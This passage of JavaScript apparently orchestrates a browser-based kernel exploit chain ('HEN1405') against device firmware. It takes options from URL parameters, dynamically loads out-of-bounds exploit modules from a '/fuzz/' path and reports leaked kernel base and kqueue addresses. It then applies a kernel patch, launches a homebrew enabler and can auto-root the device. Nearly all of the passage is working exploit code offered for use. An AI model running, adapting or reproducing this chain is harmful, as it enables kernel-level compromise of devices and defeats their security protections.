        if (PARAMS.get("trimchain") !== "0" && !W.__urefOobTrimmed &&
            W.__urefPivot &&
            typeof W.__urefPivot.trimForOob === "function") {
          W.__urefOobTrimmed = true;
          var trimInfo = W.__urefPivot.trimForOob();
          emit("HEN1405", "TRIM chain graphs " + String(trimInfo || "ok"));
        }
      } catch (trimErr) {
        emit("HEN1405", "TRIM ERROR " + String(trimErr));
      }
      if (PARAMS.get("dry") !== "1") {
        try { W.__urefOobUsed = true; } catch (_) {}
      }
      var henReq = PARAMS.get("hen") === "1";
      var autoRoot = PARAMS.get("autoroot") === "1" ||
        PARAMS.get("root") === "1";
      var autoHenPatch = PARAMS.get("autohenpatch") === "1" || autoRoot;
      try { W.__urefOobPending = true; } catch (_) {}
      oobProgressStart(henReq
        ? "EXACT + HEN RUN IN PROGRESS - wait for the result"
        : (PARAMS.get("dry") === "1"
            ? "UMA MAPPING PREFLIGHT IN PROGRESS - wait for the panel"
            : "EXACT OOB RUN IN PROGRESS - wait for the result"));
      var prep = Promise.resolve(true);
      prep.then(function () {
        emit("HEN1405", "OOB LOAD dry=" +
          (PARAMS.get("dry") === "1" ? "1" : "0") +
          (henReq ? " hen=1" : "") +
          (PARAMS.get("kq") === "1" ? " kq=1" : ""));
        return withOobQuiet(function () {
          return import("/fuzz/routeoob1405.js?v=oob106").then(function (mod) {
            if (!mod || typeof mod.runRouteOob1405 !== "function") {
              emit("HEN1405", "OOB LOAD failed: runRouteOob1405 missing");
              return null;
            }
            var autoP = null;
            try {
              autoP = new URLSearchParams((persistentEnv.P || PARAMS).toString());
              if (PARAMS && PARAMS.get("kq") === "1")
                autoP.set("autopre", "1");
            } catch (_) { autoP = null; }
            var autoEnv = autoP ? Object.create(persistentEnv) : persistentEnv;
            if (autoP) {
              autoEnv.P = autoP;
              autoEnv.params = autoP;
            }
            autoEnv.loadHenTable = ensureHenPatchTable;
            return mod.runRouteOob1405(autoEnv);
          });
        });
      }).then(function (res) {
        if (res === null) return;
        emit("HEN1405", "OOB RETURN ok=" + (res && res.ok ? 1 : 0) +
          (res && res.reason ? " reason=" + String(res.reason) : "") +
          (res && res.dry ? " dry=1" : "") +
          (res && res.kq ? " kq=1" : "") +
          (res && res.kbase ? " kqKbase=" + String(res.kbase) : "") +
          (res && res.kqAddr ? " kqAddr=" + String(res.kqAddr) : "") +
          (res && res.kqRepair ? " kqRepair=" + String(res.kqRepair) : "") +
          (res && res.kqOthers ? " kqOthers=" + String(res.kqOthers) : "") +
          (res && res.kqClosed ? " kqClosed=1" : "") +
          (res && res.kqPrefLight ? " kqPrefLight=1" : "") +
          (res && res.henPatchOk ? " henPatch=1" : "") +
          (res && res.aio
            ? " aio=" + res.aio.next + "/" + res.aio.held +
              (res.aio.hit ? " hit=1" : "") : "") +
          (res && res.fHit ? " postFd=f-hit" : ""));
        if (!henReq && autoHenPatch) {
          if (res && res.ok && res.dry) {
            return runAutoHenPatchOnly(persistentEnv);
          }
          emit("HEN1405", (autoRoot ? "AUTO ROOT" : "AUTO HEN PATCH") +
            " preflight failed" +
            (res && res.reason ? " reason=" + String(res.reason) : ""));
          return;
        }
        if (henReq && res && res.ok && res.henPatchOk === 1) {
          return launchHen1405(persistentEnv).then(function (hr) {
            emit("HEN1405", "HEN LAUNCH ok=" + (hr && hr.ok ? 1 : 0) +
              (hr && hr.reason ? " reason=" + String(hr.reason) : "") +
              (hr && hr.stage ? " stage=" + String(hr.stage) : ""));
          });
        }
        if (henReq && res && res.ok && res.henPatchOk !== 1) {
          emit("HEN1405", "OOB HEN not-ready" +
            (res.henSkip ? " reason=" + String(res.henSkip) : ""));
        }
        if (!henReq) {
          try { installOobPanel(persistentEnv, res); }
          catch (e) { emit("HEN1405", "OOB PANEL ERROR " + String(e)); }
        }
      }).catch(function (e) {
        emit("HEN1405", "OOB ERROR " + String(e));
      }).then(function () {
        oobProgressStop();
      });
      return;
    }
    if (!PARAMS || PARAMS.get("routeifp") !== "1") return;
    if (!persistentEnv || !persistentEnv.ready) {
      emit("HEN1405", "ROUTEIFP WAIT no persistent pivot");
      return;
    }
    emit("HEN1405", "ROUTEIFP LOAD dst=" +
      String(PARAMS.get("dst") || "192.0.2.213"));
    import("/fuzz/routeifp1405.js?v=routeifp3").then(function (mod) {
      if (!mod || typeof mod.runRouteIfp1405 !== "function") {
        emit("HEN1405", "ROUTEIFP LOAD failed: runRouteIfp1405 missing");
        return null;
      }
      return mod.runRouteIfp1405(persistentEnv);
    }).then(function (res) {
      if (res === null) return;
      emit("HEN1405", "ROUTEIFP RETURN ok=" + (res && res.ok ? 1 : 0) +
        (res && res.reason ? " reason=" + String(res.reason) : ""));
      maybeRunOobPrep(persistentEnv);
    }).catch(function (e) {
      emit("HEN1405", "ROUTEIFP ERROR " + String(e));
    });
  }

  var api = {
    U64: U64,
    STUBS: STUBS,
    boot: boot,
    bootSetup: bootSetup,
    current: null,
    emit: emit,
  };
  W.Uref1405Env = api;

  if (PARAMS && PARAMS.get("envtest") === "1") {
    if (W.__urefPivot) {
      api.current = (PARAMS.get("persistsetup") === "1" ||
                     PARAMS.get("persistcall") === "1")
        ? bootSetup(W.__urefPivot)
        : boot(W.__urefPivot);
    }
    else emit("HEN1405-ENV", "WAIT no-window-pivot");
  }
})();


